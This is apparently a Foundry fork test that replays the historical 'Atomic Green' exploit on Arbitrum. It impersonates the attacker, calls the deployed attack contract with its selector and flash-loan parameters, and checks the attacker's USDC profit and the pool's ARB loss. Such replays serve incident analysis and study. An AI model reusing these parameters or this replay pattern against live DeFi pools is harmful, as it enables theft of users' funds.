// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { Test } from "forge-std/Test.sol";

interface IERC20Balance {
    function balanceOf(address account) external view returns (uint256);
}

/// @notice Minimal validation that the historical Atomic Green attack can be
///         replayed against Arbitrum state one block before the exploit.
contract ForkReplayTest is Test {
    address constant ATTACK_CONTRACT = 0x44d2D34E148e1Da5c4291C110f6ff0E472037255;
    address constant ATTACKER = 0xf8803DaE13A6757E53711214769B5fb52Ec26C7E;
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant ARB = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant ARB_USDC_POOL = 0xcDa53B1F66614552F834cEeF361A8D12a0B8DaD8;

    uint256 constant FORK_BLOCK = 492_104_034; // parent of the exploit block 492_104_035
    bytes4 constant RUN_SELECTOR = 0x24b912e5;

    function testForkReplay() public {
        string memory rpc = vm.envOr("ARB_RPC_URL", string(""));
        if (bytes(rpc).length == 0) {
            vm.skip(true);
            return;
        }

        vm.createSelectFork(rpc, FORK_BLOCK);

        uint256 usdcBefore = IERC20Balance(USDC).balanceOf(ATTACKER);
        uint256 poolArbBefore = IERC20Balance(ARB).balanceOf(ARB_USDC_POOL);

        vm.prank(ATTACKER, ATTACKER);
        (bool ok, bytes memory ret) = ATTACK_CONTRACT.call(
            abi.encodeWithSelector(
                RUN_SELECTOR,
                2_230_717_800_000_000_000_000_000, // 2,230,717.8 ARB flash loan
                1, // flag
                25_000_000_000 // 25,000 USDC minimum
            )
        );
        require(ok, string(ret));

        uint256 usdcAfter = IERC20Balance(USDC).balanceOf(ATTACKER);
        uint256 poolArbAfter = IERC20Balance(ARB).balanceOf(ARB_USDC_POOL);

        emit log_named_uint("attacker USDC before", usdcBefore);
        emit log_named_uint("attacker USDC after", usdcAfter);
        emit log_named_uint("attacker USDC profit", usdcAfter - usdcBefore);
        emit log_named_uint("pool ARB before", poolArbBefore);
        emit log_named_uint("pool ARB after", poolArbAfter);
        emit log_named_uint("pool ARB loss", poolArbBefore - poolArbAfter);

        assertEq(usdcAfter - usdcBefore, 29_984_270_865, "unexpected attacker profit");
        assertApproxEqAbs(
            poolArbBefore - poolArbAfter, 387_872_817_037_319_676_000_000, 1e6, "unexpected pool ARB loss"
        );
    }
}
